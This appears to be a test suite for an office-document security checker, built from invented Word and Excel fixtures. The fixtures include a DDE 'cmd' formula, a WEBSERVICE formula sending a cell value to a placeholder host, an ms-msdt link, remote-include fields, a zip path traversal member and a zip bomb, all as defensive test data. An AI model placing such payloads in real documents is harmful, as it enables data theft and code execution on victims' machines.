"""Tests for the office-toolkit commands. Standard library only. All data is invented.

Run:  python3 -I -B -m unittest discover -s office-toolkit/tests -v
"""

import ast
import contextlib
import hashlib
import io
import json
import os
import random
import struct
import subprocess
import sys
import tempfile
import unittest
import warnings
import zipfile
import zlib
from unittest import mock

HERE = os.path.dirname(os.path.abspath(__file__))
SCRIPTS = os.path.join(os.path.dirname(HERE), "scripts")
sys.path.insert(0, HERE)
sys.path.insert(0, SCRIPTS)

import office_builder as ob  # noqa: E402
import _ooxml  # noqa: E402
import office_check  # noqa: E402
import pdf_check  # noqa: E402
import redline_check  # noqa: E402

SECRET = "Zorblax-Sample-7731"
DATE = "2026-01-02T00:00:00Z"
VBA_REL = "http://schemas.microsoft.com/office/2006/relationships/vbaProject"
MIB = 1024 * 1024
WORD_BODY = '<w:document %s><w:body>%s</w:body></w:document>' % (ob.W_NS, ob.para(SECRET))
WORD_DOCTYPE = '<!DOCTYPE w:document>' + WORD_BODY


def run(script, *args, cwd):
    p = subprocess.run([sys.executable, "-I", "-B", os.path.join(SCRIPTS, script), *args], cwd=cwd,
                       capture_output=True, text=True, timeout=180)
    return p.returncode, p.stdout, p.stderr


def sha(path):
    with open(path, "rb") as fh:
        return hashlib.sha256(fh.read()).hexdigest()


def codes(result):
    return {f["code"]: f for f in result["findings"]}


def ins(text, author="Ada Example", cid=10):
    return ('<w:ins w:id="%d" w:author="%s" w:date="%s"><w:r><w:t xml:space="preserve">%s</w:t></w:r></w:ins>'
            % (cid, author, DATE, text))


def dele(text, author="Ada Example", cid=11):
    return ('<w:del w:id="%d" w:author="%s" w:date="%s"><w:r><w:delText xml:space="preserve">%s</w:delText></w:r></w:del>'
            % (cid, author, DATE, text))


def run_text(text):
    return '<w:r><w:t xml:space="preserve">%s</w:t></w:r>' % text


class Base(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.dir = os.path.realpath(self.tmp.name)

    def tearDown(self):
        self.tmp.cleanup()

    def path(self, name):
        return os.path.join(self.dir, name)

    def check(self, path, *extra):
        code, out, err = run("office_check.py", os.path.basename(path), "--root", self.dir, "--json", *extra,
                             cwd=self.dir)
        self.assertEqual(err, "", err)
        return code, json.loads(out), out

    def text(self, path, *extra):
        return run("office_check.py", os.path.basename(path), "--root", self.dir, *extra, cwd=self.dir)

    def in_process(self, path):
        """office_check run in this process, so a test can shrink a limit with mock."""
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            code = office_check.main([path, "--root", self.dir, "--json"])
        return code, json.loads(out.getvalue())

    def assertNotChecked(self, path, reason):
        """Exit 2, the documented refusal, and the reason it names."""
        code, result = self.in_process(path)
        self.assertEqual(code, 2, result)
        self.assertEqual(result["exit"], 2)
        self.assertIn(reason, result.get("refused", ""))


class WordChecks(Base):
    def test_clean_document_exits_zero_and_carries_the_notice(self):
        path = ob.word(ob.para("Invented heading")).save(self.path("clean.docx"))
        before = sha(path)
        code, result, _ = self.check(path)
        self.assertEqual(code, 0, result)
        self.assertEqual(result["exit"], 0)
        self.assertEqual(result["kind"], "docx")
        self.assertIn("not an instruction", result["notice"])
        self.assertEqual([f for f in result["findings"] if f["severity"] != "info"], [])
        self.assertEqual(sha(path), before)

    def test_comments_at_a_declared_part_are_counted(self):
        pkg = ob.word(ob.para("Body"))
        pkg.part("review/notes.xml", '<w:comments %s><w:comment w:id="0" w:author="Ada Example"/>'
                 '</w:comments>' % ob.W_NS)
        pkg.rel("word/document.xml", "comments", "/review/notes.xml")
        code, result, output = self.check(pkg.save(self.path("review.docx")))
        self.assertEqual(code, 1, result)
        self.assertEqual(codes(result)["comments"]["count"], 1)
        self.assertNotIn("Ada Example", output)

    def test_external_template_is_critical_and_its_target_stays_hidden(self):
        pkg = ob.add_settings(ob.word(ob.para("Body")), "https://templates.invalid/%s.dotm" % SECRET)
        path = pkg.save(self.path("template.docx"))
        code, result, out = self.check(path)
        self.assertEqual(code, 1)
        found = codes(result)["external-attachedTemplate"]
        self.assertEqual(found["severity"], "critical")
        self.assertIn("https address", found["note"])
        self.assertNotIn(SECRET, out)
        code, result, out = self.check(path, "--allow-values")
        self.assertIn(SECRET, out)

    def test_fields_hidden_text_changes_comments_and_macros_are_found(self):
        body = (
            '<w:p><w:fldSimple w:instr=\' INCLUDEPICTURE "https://images.invalid/a.png" \'>'
            '<w:r><w:t>x</w:t></w:r></w:fldSimple></w:p>'
            '<w:p><w:r><w:rPr><w:vanish/></w:rPr><w:t>%s</w:t></w:r></w:p>'
            '<w:p>%s</w:p>'
            '<w:p><w:fldSimple w:instr=" PAGE "><w:r><w:t>1</w:t></w:r></w:fldSimple></w:p>' % (SECRET, ins("added"))
        )
        pkg = ob.add_comments(ob.word(body, macro=True, with_core=True), [("0", "Bea Invented", SECRET)])
        pkg.part("word/vbaProject.bin", b"\x00invented macro bytes", "application/vnd.ms-office.vbaProject")
        pkg.rel("word/document.xml", VBA_REL, "vbaProject.bin")
        path = pkg.save(self.path("risky.docm"))
        code, result, out = self.check(path)
        self.assertEqual(code, 1)
        found = codes(result)
        self.assertEqual(found["macro-project"]["severity"], "critical")
        self.assertEqual(found["reaching-field"]["severity"], "critical")
        self.assertIn("INCLUDEPICTURE", found["reaching-field"]["note"])
        self.assertEqual(found["hidden-text"]["count"], 1)
        self.assertEqual(found["tracked-changes"]["count"], 1)
        self.assertEqual(found["comments"]["count"], 1)
        self.assertEqual(found["fields"]["count"], 1)
        self.assertIn("document-properties", found)
        for leaked in (SECRET, "Bea Invented", "Ada Example", "images.invalid"):
            self.assertNotIn(leaked, out)
        _, result, out = self.check(path, "--allow-values")
        self.assertIn("Bea Invented", out)

    def test_structure_problems_are_reported(self):
        body = ('<w:p><w:del w:id="1" w:author="A" w:date="%s"><w:r><w:t>wrong</w:t></w:r></w:del></w:p>'
                '<w:p w14:paraId="90000000"><w:r><w:t> lead</w:t></w:r></w:p>'
                '<w:p><w:bookmarkStart w:id="3" w:name="a"/><w:bookmarkStart w:id="3" w:name="b"/></w:p>'
                '<w:p><w:commentRangeStart w:id="7"/><w:r><w:t>c</w:t></w:r></w:p>' % DATE)
        pkg = ob.word(body)
        pkg.raw.append(("word/orphan.xml", "<invented/>"))
        pkg.rel("word/document.xml", "image", "media/missing.png")
        path = pkg.save(self.path("damaged.docx"))
        _, result, _ = self.check(path)
        found = codes(result)
        for code in ("text-inside-deletion", "paragraph-id-out-of-range", "duplicate-bookmark-id",
                     "comment-range-unpaired", "comment-marker-without-comment", "broken-relationship",
                     "whitespace-not-preserved", "unreferenced-part"):
            self.assertIn(code, found, code)

    def test_text_output_is_a_table_with_the_notice(self):
        path = ob.word(ob.para("Body")).save(self.path("plain.docx"))
        code, out, err = self.text(path)
        self.assertEqual(code, 0, err)
        self.assertIn("not an instruction", out)
        self.assertIn("Exit 0.", out)

    def test_fields_that_query_run_or_insert_are_reaching(self):
        names = ("MACROBUTTON", "DATABASE", "ADDIN", "GOTOBUTTON", "AUTOTEXT")
        body = "".join('<w:p><w:fldSimple w:instr=" %s Invented %s "><w:r><w:t>x</w:t></w:r></w:fldSimple></w:p>'
                       % (n, SECRET) for n in names)
        path = ob.word(body).save(self.path("more-fields.docx"))
        code, result, out = self.check(path)
        self.assertEqual(code, 1, result)
        found = codes(result)["reaching-field"]
        self.assertEqual(found["severity"], "critical")
        self.assertEqual(found["count"], 5)
        for n in names:
            self.assertIn(n, found["note"])
        self.assertNotIn(SECRET, out)

    def test_fields_in_comments_and_in_the_glossary_are_read(self):
        pkg = ob.add_comments(ob.word(ob.para("Body")), [("0", "Bea Invented", "note")])
        pkg.parts["word/comments.xml"] = (ob.HEAD + (
            '<w:comments %s><w:comment w:id="0" w:author="Bea Invented"><w:p>'
            '<w:fldSimple w:instr=\' INCLUDEPICTURE "https://images.invalid/a.png" \'><w:r><w:t>x</w:t></w:r>'
            '</w:fldSimple></w:p></w:comment></w:comments>' % ob.W_NS)).encode()
        # The glossary is found by its relationship, under a name nothing else would match.
        pkg.part("word/stash/blocks.xml", ob.HEAD + (
            '<w:glossaryDocument %s><w:docParts><w:docPart><w:docPartBody><w:p>'
            '<w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText> INCLUDETEXT "c:\\\\invented.docx" </w:instrText></w:r>'
            '<w:r><w:fldChar w:fldCharType="end"/></w:r></w:p></w:docPartBody></w:docPart></w:docParts>'
            '</w:glossaryDocument>' % ob.W_NS))
        pkg.rel("word/document.xml", "glossaryDocument", "stash/blocks.xml")
        path = pkg.save(self.path("glossary.docx"))
        code, result, _ = self.check(path)
        self.assertEqual(code, 1, result)
        where = {f["where"]: f for f in result["findings"] if f["code"] == "reaching-field"}
        self.assertEqual(set(where), {"word/comments.xml", "word/stash/blocks.xml"})
        self.assertIn("INCLUDEPICTURE", where["word/comments.xml"]["note"])
        self.assertIn("INCLUDETEXT", where["word/stash/blocks.xml"]["note"])

    def test_mail_merge_connection_and_query(self):
        pkg = ob.add_settings(ob.word(ob.para("Body")))
        pkg.parts["word/settings.xml"] = (ob.HEAD + (
            '<w:settings %s><w:mailMerge><w:mainDocumentType w:val="formLetters"/><w:linkToQuery/>'
            '<w:dataType w:val="native"/><w:connectString w:val="Provider=Invented;Data Source=%s"/>'
            '<w:query w:val="SELECT * FROM `Invented`"/></w:mailMerge></w:settings>' % (ob.W_NS, SECRET))).encode()
        path = pkg.save(self.path("merge.docx"))
        code, result, out = self.check(path)
        self.assertEqual(code, 1, result)
        found = codes(result)["mail-merge-data-source"]
        self.assertEqual(found["severity"], "critical")
        self.assertEqual(found["where"], "word/settings.xml")
        self.assertNotIn(SECRET, out)
        _, _, out = self.check(path, "--allow-values")
        self.assertIn(SECRET, out)

    def test_links_are_graded_by_what_following_them_does(self):
        made_up = SECRET.lower() + ":open"
        body = ('<w:p><w:fldSimple w:instr=\' HYPERLINK "search-ms:query=invented" \'><w:r><w:t>a</w:t></w:r></w:fldSimple></w:p>'
                '<w:p><w:fldSimple w:instr=\' HYPERLINK "https://pages.invalid/" \'><w:r><w:t>b</w:t></w:r></w:fldSimple></w:p>'
                '<w:p><w:fldSimple w:instr=\' HYPERLINK \\l "Invented" \'><w:r><w:t>c</w:t></w:r></w:fldSimple></w:p>')
        pkg = ob.word(body)
        for target in ("https://pages.invalid/", "mailto:someone@mail.invalid", "file:///C:/invented/a.docx",
                       "ms-msdt:/id PCWDiagnostic /skip force", "search-ms:query=invented",
                       "ms-officecmd:invented", "ms-word:ofe|u|https://pages.invalid/a.docx",
                       "MS-EXCEL:ofe|u|https://pages.invalid/a.xlsx", made_up):
            pkg.rel("word/document.xml", "hyperlink", target, external=True)
        path = pkg.save(self.path("links.docx"))
        code, result, out = self.check(path)
        self.assertEqual(code, 1, result)
        rows = {(f["code"], f["where"]): f for f in result["findings"]}
        self.assertIn(("link-to-local-handler", "package"), rows)
        handler = rows[("link-to-local-handler", "package")]
        self.assertEqual(handler["severity"], "warning")
        self.assertEqual(handler["count"], 6)
        for kind in ("ms-msdt address", "search-ms address", "ms-officecmd address",
                     "ms-word address", "ms-excel address", "another scheme address"):
            self.assertIn(kind, handler["note"])
        self.assertEqual(rows[("hyperlinks", "package")]["count"], 2)
        self.assertEqual(rows[("hyperlinks", "package")]["severity"], "info")
        self.assertEqual(rows[("link-to-local-or-network-path", "package")]["count"], 1)
        self.assertEqual(rows[("link-to-local-handler", "word/document.xml")]["count"], 1)
        self.assertEqual(rows[("fields", "word/document.xml")]["count"], 2)
        self.assertNotIn(SECRET.lower(), out.lower())

    def test_active_parts_are_found_by_content_type_and_relationship(self):
        pkg = ob.word(ob.para("Body"))
        pkg.part("word/media/one.bin", b"\x00invented", "application/vnd.ms-office.vbaProject")
        pkg.part("word/media/two.dat", b"\x00invented", "application/octet-stream")
        pkg.rel("word/document.xml", "http://schemas.microsoft.com/office/2006/relationships/wordVbaData", "media/two.dat")
        pkg.part("word/media/three.bin", b"\x00invented", "application/octet-stream")
        pkg.rel("word/document.xml", "oleObject", "media/three.bin")
        pkg.part("word/media/four.xml", "<invented/>", "application/vnd.ms-office.activeX+xml")
        pkg.part("word/media/five.dat", b"\x00invented", "application/vnd.openxmlformats-officedocument.oleObject")
        path = pkg.save(self.path("renamed.docx"))
        code, result, _ = self.check(path)
        self.assertEqual(code, 1, result)
        found = codes(result)
        self.assertEqual(found["macro-project"]["count"], 2)
        self.assertEqual(found["embedded-object"]["count"], 2)
        self.assertEqual(found["activex"]["count"], 1)


class Refusals(Base):
    def assertRefused(self, path, root=None):
        code, out, err = run("office_check.py", path, "--root", root or self.dir, "--json", cwd=self.dir)
        self.assertEqual(code, 2, out + err)
        self.assertEqual(err, "")
        result = json.loads(out)
        self.assertEqual(result["exit"], 2)
        self.assertIn("refused", result)
        return result["refused"]

    def raw_zip(self, name, members):
        path = self.path(name)
        with warnings.catch_warnings():
            warnings.simplefilter("ignore")
            with zipfile.ZipFile(path, "w") as z:
                for member, data in members:
                    z.writestr(zipfile.ZipInfo(member), data)
        return path

    def test_member_that_leaves_the_package(self):
        path = self.raw_zip("trav.docx", [("[Content_Types].xml", "<Types/>"), ("../evil.xml", "<x/>")])
        self.assertIn("leaves the package", self.assertRefused(path))

    def test_duplicate_member(self):
        path = self.raw_zip("dup.docx", [("word/document.xml", "<a/>"), ("word/document.xml", "<b/>")])
        self.assertIn("twice", self.assertRefused(path))

    def test_members_that_differ_only_in_case(self):
        path = self.raw_zip("case.docx", [("word/document.xml", "<a/>"), ("Word/Document.xml", "<b/>")])
        self.assertIn("case", self.assertRefused(path))

    def test_document_type_declaration(self):
        pkg = ob.word(ob.para("Body"))
        pkg.parts["word/document.xml"] = (ob.HEAD + WORD_DOCTYPE).encode()
        path = pkg.save(self.path("doctype.docx"))
        self.assertIn("document type", self.assertRefused(path))

    def test_not_a_zip(self):
        path = self.path("notzip.docx")
        with open(path, "w") as fh:
            fh.write("invented plain text")
        self.assertIn("not an Office package", self.assertRefused(path))

    def test_office_main_parts_at_unsupported_paths_are_refused(self):
        for kind in _ooxml.MAIN_PARTS:
            with self.subTest(kind=kind):
                pkg = ob.Pkg().part("parts/main.xml", "<document/>", kind)
                pkg.rel("", "officeDocument", "parts/main.xml")
                path = pkg.save(self.path("displaced." + kind))
                self.assertIn("not a Word, Excel or PowerPoint package", self.assertRefused(path))

    def test_legacy_binary(self):
        path = self.path("legacy.doc")
        with open(path, "wb") as fh:
            fh.write(b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 64)
        self.assertIn("legacy", self.assertRefused(path))

    def test_symbolic_link(self):
        target = ob.word(ob.para("Body")).save(self.path("real.docx"))
        link = self.path("link.docx")
        os.symlink(target, link)
        self.assertIn("symbolic link", self.assertRefused(link))

    def test_file_outside_the_root(self):
        other = tempfile.TemporaryDirectory()
        self.addCleanup(other.cleanup)
        path = ob.word(ob.para("Body")).save(os.path.join(os.path.realpath(other.name), "away.docx"))
        self.assertIn("outside", self.assertRefused(path))

    def test_damaged_member_is_not_checked(self):
        pkg = ob.word(ob.para("Body"))
        path = self.path("crc.docx")
        with zipfile.ZipFile(path, "w", zipfile.ZIP_STORED) as z:
            z.writestr("_rels/.rels", ob.HEAD + '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                       '<Relationship Id="rId1" Type="%sofficeDocument" Target="word/document.xml"/></Relationships>' % ob.REL)
            z.writestr("word/document.xml", pkg.parts["word/document.xml"])
        with open(path, "rb") as fh:
            data = fh.read()
        with open(path, "wb") as fh:
            fh.write(data.replace(b"Body", b"Bodz", 1))
        self.assertIn("not checked", self.assertRefused(path))

    def test_spreadsheet_formats_other_than_a_package_are_refused(self):
        path = self.raw_zip("odd.docx", [("[Content_Types].xml", "<Types/>"), ("content.xml", "<x/>")])
        self.assertIn("not a Word, Excel or PowerPoint", self.assertRefused(path))

    def test_symbolic_link_inside_the_zip(self):
        path = self.path("zlink.docx")
        info = zipfile.ZipInfo("word/document.xml")
        info.external_attr = 0o120777 << 16
        with zipfile.ZipFile(path, "w") as z:
            z.writestr(info, "../../invented-target")
        self.assertIn("symbolic link", self.assertRefused(path))


class DocumentTypeRefusals(Base):
    """An inert document type declaration is refused in each supported encoding."""

    def refused(self, data, script="office_check.py"):
        pkg = ob.word(ob.para("Body"))
        pkg.parts["word/document.xml"] = data
        path = pkg.save(self.path("dtd.docx"))
        if script == "office_check.py":
            args = (os.path.basename(path),)
        else:
            ob.word(ob.para("Body")).save(self.path("plain.docx"))
            args = ("plain.docx", os.path.basename(path))
        code, out, err = run(script, *args, "--root", self.dir, "--json", cwd=self.dir)
        self.assertEqual(err, "")
        self.assertEqual(code, 2, out)
        result = json.loads(out)
        self.assertEqual(result["exit"], 2)
        self.assertIn("word/document.xml declares a document type; refused", result["refused"])
        self.assertNotIn(SECRET, out)
        return result

    def test_utf16_little_endian_without_a_byte_order_mark(self):
        data = (WORD_DOCTYPE).encode("utf-16-le")
        self.assertNotIn(data[:2], (b"\xff\xfe", b"\xfe\xff"))
        self.refused(data)

    def test_utf16_big_endian_without_a_byte_order_mark(self):
        data = (WORD_DOCTYPE).encode("utf-16-be")
        self.assertNotIn(data[:2], (b"\xff\xfe", b"\xfe\xff"))
        self.refused(data)

    def test_utf16_with_a_byte_order_mark(self):
        self.refused(b"\xff\xfe" + (WORD_DOCTYPE).encode("utf-16-le"))
        self.refused(b"\xfe\xff" + (WORD_DOCTYPE).encode("utf-16-be"))

    def test_latin1_declared_part(self):
        head = '<?xml version="1.0" encoding="ISO-8859-1"?>'
        self.refused((head + WORD_DOCTYPE.replace(SECRET, "café")).encode("latin-1"))

    def test_utf8_document_type(self):
        self.refused((ob.HEAD + WORD_DOCTYPE).encode("utf-8"))

    def test_redline_check_refuses_too(self):
        self.refused((WORD_DOCTYPE).encode("utf-16-le"), script="redline_check.py")

    def test_utf16_part_without_a_document_type_is_read(self):
        body = ("<w:document %s><w:body><w:p><w:r><w:rPr><w:vanish/></w:rPr><w:t>%s</w:t></w:r></w:p>"
                "</w:body></w:document>" % (ob.W_NS, SECRET))
        for data in (body.encode("utf-16-le"), body.encode("utf-16-be"),
                     b"\xff\xfe" + ('<?xml version="1.0" encoding="UTF-16"?>' + body).encode("utf-16-le")):
            pkg = ob.word("")
            pkg.parts["word/document.xml"] = data
            path = pkg.save(self.path("utf16.docx"))
            code, result, out = self.check(path)
            self.assertEqual(code, 1, result)
            found = codes(result)
            self.assertEqual(found["hidden-text"]["count"], 1)
            self.assertNotIn("xml-not-well-formed", found)
            self.assertNotIn(SECRET, out)

    def test_the_words_in_a_comment_are_not_a_declaration(self):
        root = _ooxml.parse_xml(b"<a><!-- <!DOCTYPE x [<!ENTITY y 'z'>]> --><![CDATA[<!DOCTYPE>]]></a>", "part.xml")
        self.assertEqual(root.tag, "a")
        self.assertEqual(root.text, "<!DOCTYPE>")

    def test_not_well_formed_and_unknown_encodings_read_as_damage(self):
        self.assertIsNone(_ooxml.parse_xml(b"<a><b></a>", "part.xml"))
        self.assertIsNone(_ooxml.parse_xml(b'<?xml version="1.0" encoding="x-invented"?><a/>', "part.xml"))


class PackageLimits(Base):
    """Every limit SKILL.md names refuses the package with exit 2 and says which one.
    The large limits are shrunk with mock, so no test writes a large file."""

    def word(self, name, extra=()):
        pkg = ob.word(ob.para("Body"))
        for member, data in extra:
            pkg.part(member, data, "application/octet-stream")
        return pkg.save(self.path(name))

    def test_encrypted_member(self):
        path = self.word("enc.docx")
        ob.patch_zip(path, "word/document.xml", local={"flags": 0x1}, central={"flags": 0x1})
        self.assertNotChecked(path, "an encrypted member; not read")

    def test_encrypted_flag_in_the_local_header_only(self):
        path = self.word("enc-local.docx")
        ob.patch_zip(path, "word/document.xml", local={"flags": 0x1})
        self.assertNotChecked(path, "an encrypted member; not read")

    def test_member_count(self):
        path = self.word("count.docx")
        with mock.patch.object(_ooxml, "MAX_MEMBERS", 2):
            self.assertNotChecked(path, "more than 2 members in the package; refused")

    def assertRefusedBeforeTheZipIsOpened(self, path):
        """The member count is read from the end record and the directory, before
        zipfile builds an entry for each member."""
        with mock.patch.object(_ooxml, "MAX_MEMBERS", 2), \
                mock.patch.object(_ooxml.zipfile, "ZipFile", side_effect=AssertionError("opened")):
            self.assertNotChecked(path, "more than 2 members in the package; refused")

    def test_member_count_is_read_before_the_zip_is_opened(self):
        self.assertRefusedBeforeTheZipIsOpened(self.word("early.docx"))

    def test_an_end_record_that_understates_the_member_count(self):
        path = self.word("understated.docx")
        with open(path, "rb") as fh:
            data = bytearray(fh.read())
        end = data.rfind(b"PK\x05\x06")
        struct.pack_into("<HH", data, end + 8, 1, 1)
        with open(path, "wb") as fh:
            fh.write(bytes(data))
        self.assertRefusedBeforeTheZipIsOpened(path)

    def zip64_end(self, path):
        """The end of the package rewritten with a zip64 end record and its locator,
        as zip writers do for large packages; the plain end record then holds only
        the zip64 markers."""
        with open(path, "rb") as fh:
            data = fh.read()
        end = data.rfind(b"PK\x05\x06")
        entries, cd_size, cd_offset = struct.unpack_from("<HLL", data, end + 10)
        record = struct.pack("<4sQHHLLQQQQ", b"PK\x06\x06", 44, 45, 45, 0, 0, entries, entries, cd_size, cd_offset)
        locator = struct.pack("<4sLQL", b"PK\x06\x07", 0, end, 1)
        tail = struct.pack("<4sHHHHLLH", b"PK\x05\x06", 0, 0, 0xFFFF, 0xFFFF, 0xFFFFFFFF, 0xFFFFFFFF, 0)
        with open(path, "wb") as fh:
            fh.write(data[:end] + record + locator + tail)
        return path

    def test_a_zip64_end_record_is_read_and_counted(self):
        path = self.zip64_end(self.word("end64.docx"))
        code, result = self.in_process(path)
        self.assertEqual(code, 0, result)
        self.assertRefusedBeforeTheZipIsOpened(path)

    def test_the_limits_skill_md_names_are_the_ones_in_the_code(self):
        with open(os.path.join(os.path.dirname(HERE), "SKILL.md"), encoding="utf-8") as fh:
            skill = fh.read()
        office = "(%d MiB file, %s members, %d MiB a part, %d MiB in all, a compression ratio of %d to 1)" % (
            _ooxml.MAX_FILE // MIB, format(_ooxml.MAX_MEMBERS, ","), _ooxml.MAX_PART // MIB,
            _ooxml.MAX_TOTAL // MIB, _ooxml.MAX_RATIO)
        self.assertIn(office, skill)
        pdf = ("a file up to %d MiB, each compressed stream expanded up to %d MiB, object streams up to "
               "%d MiB in all and every stream up to %s MiB in all") % (
            pdf_check.MAX_FILE // MIB, pdf_check.MAX_STREAM // MIB, pdf_check.MAX_INFLATED // MIB,
            format(pdf_check.MAX_SCAN_INFLATED // MIB, ","))
        self.assertIn(pdf, " ".join(skill.split()))

    def test_size_of_one_part(self):
        path = self.word("part.docx", [("word/media/pad.bin", b"a" * (MIB + 1))])
        with mock.patch.object(_ooxml, "MAX_PART", MIB):
            self.assertNotChecked(path, "a member would unpack to more than 1 MiB; refused")

    def test_total_unpacked_size(self):
        noise = random.Random(7)
        path = self.word("total.docx", [("word/media/a.bin", noise.randbytes(600 * 1024)),
                                        ("word/media/b.bin", noise.randbytes(600 * 1024))])
        with mock.patch.object(_ooxml, "MAX_TOTAL", MIB):
            self.assertNotChecked(path, "the package would unpack to more than 1 MiB; refused")

    def test_compression_ratio(self):
        path = self.word("ratio.docx", [("word/media/zeros.bin", bytes(4 * MIB))])
        self.assertLess(os.path.getsize(path), 64 * 1024)
        self.assertNotChecked(path, "a member is compressed more than 400 to 1; refused")

    def test_file_size(self):
        noise = random.Random(11)
        path = self.word("big.docx", [("word/media/noise.bin", noise.randbytes(MIB + 4096))])
        with mock.patch.object(_ooxml, "MAX_FILE", MIB):
            self.assertNotChecked(path, "the file is larger than 1 MiB; refused")

    def test_encrypted_office_file_in_a_compound_file(self):
        path = self.path("protected.docx")
        with open(path, "wb") as fh:
            fh.write(b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 56 + "EncryptedPackage".encode("utf-16-le"))
        self.assertNotChecked(path, "a legacy binary or password-protected Office file; not read")

    def test_local_header_understates_the_size(self):
        path = self.word("local.docx")
        with zipfile.ZipFile(path) as z:
            size = z.getinfo("word/document.xml").file_size
        ob.patch_zip(path, "word/document.xml", local={"usize": size - 10})
        self.assertNotChecked(path, "the local and central headers of a member disagree; refused")

    def test_central_header_understates_the_size(self):
        path = self.word("central.docx")
        with zipfile.ZipFile(path) as z:
            size = z.getinfo("word/document.xml").file_size
        ob.patch_zip(path, "word/document.xml", central={"usize": size - 10})
        self.assertNotChecked(path, "the local and central headers of a member disagree; refused")

    def test_both_headers_understate_the_size(self):
        path = self.word("both.docx")
        with zipfile.ZipFile(path) as z:
            size = z.getinfo("word/document.xml").file_size
        ob.patch_zip(path, "word/document.xml", local={"usize": size - 10}, central={"usize": size - 10})
        self.assertNotChecked(path, "a member unpacks to more than its stated size; refused")

    def test_a_package_within_the_limits_is_read(self):
        member = "word/media/pad.bin"
        path = self.word("fine.docx", [(member, b"invented")])
        with mock.patch.object(_ooxml.Package, "read", autospec=True,
                               side_effect=_ooxml.Package.read) as read:
            code, result = self.in_process(path)
        self.assertEqual(code, 0, result)
        self.assertEqual([call.args[1] for call in read.call_args_list].count(member), 1)

    def test_member_comment_bytes_are_not_directory_headers(self):
        path = self.path("zip-comment.docx")
        original = self.word("zip-original.docx")
        with zipfile.ZipFile(original) as source, zipfile.ZipFile(path, "w") as target:
            for item in source.infolist():
                item.comment = b"PK\x01\x02" * 3
                target.writestr(item, source.read(item))
            count = len(source.infolist())
        with mock.patch.object(_ooxml, "MAX_MEMBERS", count):
            code, result = self.in_process(path)
        self.assertEqual(code, 0, result)

    def rewrite(self, source, name, zip64=False, stream=False):
        """The same members written again with zip64 local headers, or as a stream
        with data descriptors (sizes after the data), as other zip writers do."""
        with zipfile.ZipFile(source) as z:
            members = [(i.filename, z.read(i)) for i in z.infolist()]

        class Unseekable:
            def __init__(self, fh):
                self.fh = fh

            def write(self, data):
                return self.fh.write(data)

            def flush(self):
                self.fh.flush()

        path = self.path(name)
        with open(path, "wb") as raw:
            with zipfile.ZipFile(Unseekable(raw) if stream else raw, "w", zipfile.ZIP_DEFLATED) as z:
                for member, data in members:
                    with z.open(member, "w", force_zip64=zip64) as fh:
                        fh.write(data)
        return path

    def test_zip64_local_headers_are_read(self):
        original = self.word("plain64.docx")
        # Older zipfile versions write the ZIP64 extra field without replacing
        # small legacy sizes unless the member exceeds ZIP64_LIMIT.
        with mock.patch.object(zipfile, "ZIP64_LIMIT", 128):
            path = self.rewrite(original, "zip64.docx", zip64=True)
        with open(path, "rb") as fh:
            self.assertEqual(fh.read(30)[22:26], b"\xff\xff\xff\xff")
        code, result = self.in_process(path)
        self.assertEqual(code, 0, result)

    def test_data_descriptors_are_read(self):
        path = self.rewrite(self.word("plain-dd.docx"), "stream.docx", stream=True)
        with zipfile.ZipFile(path) as z:
            self.assertTrue(all(i.flag_bits & 0x8 for i in z.infolist()))
        code, result = self.in_process(path)
        self.assertEqual(code, 0, result)


class ExcelChecks(Base):
    def test_calling_functions_in_cells_names_and_rules(self):
        cf = ('<conditionalFormatting sqref="A1"><cfRule type="expression" priority="1">'
              '<formula>WEBSERVICE("https://q.invalid")&lt;&gt;""</formula></cfRule></conditionalFormatting>'
              '<dataValidations count="1"><dataValidation type="custom" sqref="B1">'
              '<formula1>LEN(_xlfn.WEBSERVICE("https://q.invalid"))&gt;0</formula1></dataValidation></dataValidations>')
        rows = '<row r="1">%s%s</row>' % (ob.cell("A1", "0", 'WEBSERVICE("https://q.invalid/?id="&amp;B1)'),
                                          ob.cell("B1", "7"))
        names = '<definedName name="Pull">_xlfn.WEBSERVICE("https://q.invalid")</definedName>'
        path = ob.workbook([(SECRET, rows, None)], names, {1: cf}).save(self.path("calls.xlsx"))
        code, result, out = self.check(path)
        self.assertEqual(code, 1)
        hits = [f for f in result["findings"] if f["code"] == "formula-webservice"]
        self.assertEqual({f["severity"] for f in hits}, {"critical"})
        notes = " ".join(f["note"] for f in hits)
        self.assertIn("cell formulas at A1", notes)
        self.assertIn("defined names", notes)
        self.assertIn("conditional format or data validation rules", notes)
        rule_hit = [f for f in hits if "rules" in f["note"]][0]
        self.assertEqual(rule_hit["count"], 2)
        self.assertNotIn(SECRET, out)
        self.assertNotIn("q.invalid", out)
        self.assertIn("sheet 1", out)

    def test_dynamic_data_exchange_and_strings_are_told_apart(self):
        rows = '<row r="1">%s%s</row>' % (ob.cell("A1", "0", "cmd|' /C invented'!A0"),
                                          ob.cell("A2", "0", '"a|b"&amp;"WEBSERVICE("'))
        path = ob.workbook([("S", rows, None)]).save(self.path("dde.xlsx"))
        _, result, _ = self.check(path)
        found = codes(result)
        self.assertEqual(found["formula-dynamic-data-exchange"]["severity"], "critical")
        self.assertEqual(found["formula-dynamic-data-exchange"]["count"], 1)
        self.assertNotIn("formula-webservice", found)

    def test_very_hidden_sheet_cached_error_and_uncalculated_formula(self):
        rows = '<row r="1">%s%s</row>' % ('<c r="A1" t="e"><f>B1/0</f><v>#REF!</v></c>', ob.cell("C1", None, "1+1"))
        path = ob.workbook([("Shown", "", None), ("Kept", rows, "veryHidden")]).save(self.path("hidden.xlsx"))
        _, result, _ = self.check(path)
        found = codes(result)
        self.assertEqual(found["hidden-sheet"]["where"], "sheet 2")
        self.assertIn("veryHidden", found["hidden-sheet"]["note"])
        self.assertIn("#REF! at A1", found["error-cells"]["note"])
        self.assertEqual(found["formula-not-calculated"]["count"], 1)

    def test_links_to_other_workbooks(self):
        pkg = ob.workbook([("S", "", None)])
        pkg.part("xl/externalLinks/externalLink1.xml",
                 ob.HEAD + '<externalLink %s><externalBook r:id="rId1"/></externalLink>' % ob.S_NS,
                 "application/vnd.openxmlformats-officedocument.spreadsheetml.externalLink+xml")
        pkg.rel("xl/workbook.xml", "externalLink", "externalLinks/externalLink1.xml")
